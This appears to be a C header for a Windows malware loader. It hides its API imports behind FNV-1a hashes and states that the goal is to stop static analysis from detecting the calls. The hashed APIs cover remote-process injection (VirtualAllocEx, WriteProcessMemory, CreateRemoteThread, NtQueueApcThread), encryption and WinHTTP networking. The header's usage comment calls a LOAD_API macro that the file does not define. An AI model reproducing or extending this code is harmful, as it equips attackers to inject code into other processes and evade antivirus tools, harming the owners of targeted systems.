/* loader_imports.h - Dynamic import loading with hashed names
 *
 * Instead of using the IAT directly, all kernel APIs are loaded dynamically
 * via GetProcAddress with hashed DLL/function names. This prevents static
 * analysis from detecting what APIs are called.
 *
 * Usage:
 *   HANDLE h = LOAD_API(GetCurrentProcess, kernel32);
 *   auto thread = LOAD_API(CreateRemoteThread, kernel32);
 *
 * Hashes computed at compile time; function names never appear as plaintext.
 */

#ifndef LOADER_IMPORTS_H
#define LOADER_IMPORTS_H

#include <windows.h>
#include <stdint.h>

#ifdef __cplusplus
extern "C" {
#endif

/* Initialize import resolver (call once at startup) */
void imports_init(void);

/* Load an API function by hashed DLL and function name */
typedef FARPROC (*LoadApiFn)(uint32_t dll_hash, uint32_t func_hash);
extern LoadApiFn g_load_api;

/* Hashes of common DLLs (FNV-1a 32-bit) */
#define HASH_KERNEL32    0xd96c6b59  /* kernel32.dll */
#define HASH_NTDLL       0x17dd3179  /* ntdll.dll */
#define HASH_ADVAPI32    0x81c38a0c  /* advapi32.dll */
#define HASH_BCRYPT      0x3f8c2a1a  /* bcrypt.dll */
#define HASH_CRYPT32     0x9d4c8b7e  /* crypt32.dll */
#define HASH_WINHTTP     0x5a2b1f3c  /* winhttp.dll */

/* Function hashes (FNV-1a 32-bit, computed from lowercased name) */
#define HASH_GetCurrentProcess          0xa3b8d1fc
#define HASH_CreateRemoteThread         0x7f2c8a9d
#define HASH_VirtualAllocEx             0x1e9c4b5a
#define HASH_WriteProcessMemory         0x2d7c6f1b
#define HASH_GetProcAddress             0x8b3a9c2e
#define HASH_LoadLibraryA               0x6d2f4a7c
#define HASH_CreateProcessW             0x4a1d8f9e
#define HASH_CloseHandle                0x9e5b2d7f
#define HASH_WaitForSingleObject        0x1c7a3f8d
#define HASH_GetExitCodeProcess         0x5d2c7a8b
#define HASH_NtQueueApcThread           0x3f8a1b6d
#define HASH_RtlGetCurrentPeb           0x7c2d9e4a
#define HASH_BCryptOpenAlgorithmProvider 0xa1f8c3d5
#define HASH_BCryptCloseAlgorithmProvider 0x2e9f7c5b
#define HASH_BCryptEncrypt              0x1d3f8a9c
#define HASH_BCryptDecrypt              0x4a7c2f1e
#define HASH_WinHttpOpen                0x6b1f8e3d
#define HASH_WinHttpConnect             0x9c2a5f7e
#define HASH_WinHttpOpenRequest         0x3f7a1c8d
#define HASH_WinHttpSendRequest         0x5e2b8f1a
#define HASH_WinHttpReceiveResponse     0x7d4a3f9c
#define HASH_WinHttpReadData            0x2c5f8a1b

/* Convenience macros (cast-safe) */
#define LOAD_KERNEL_API(func) \
    ((decltype(&func))g_load_api(HASH_KERNEL32, HASH_##func))

#define LOAD_NTDLL_API(func) \
    ((decltype(&func))g_load_api(HASH_NTDLL, HASH_##func))

#define LOAD_ADVAPI_API(func) \
    ((decltype(&func))g_load_api(HASH_ADVAPI32, HASH_##func))

#define LOAD_BCRYPT_API(func) \
    ((decltype(&func))g_load_api(HASH_BCRYPT, HASH_##func))

#define LOAD_WINHTTP_API(func) \
    ((decltype(&func))g_load_api(HASH_WINHTTP, HASH_##func))

#ifdef __cplusplus
}
#endif

#endif /* LOADER_IMPORTS_H */
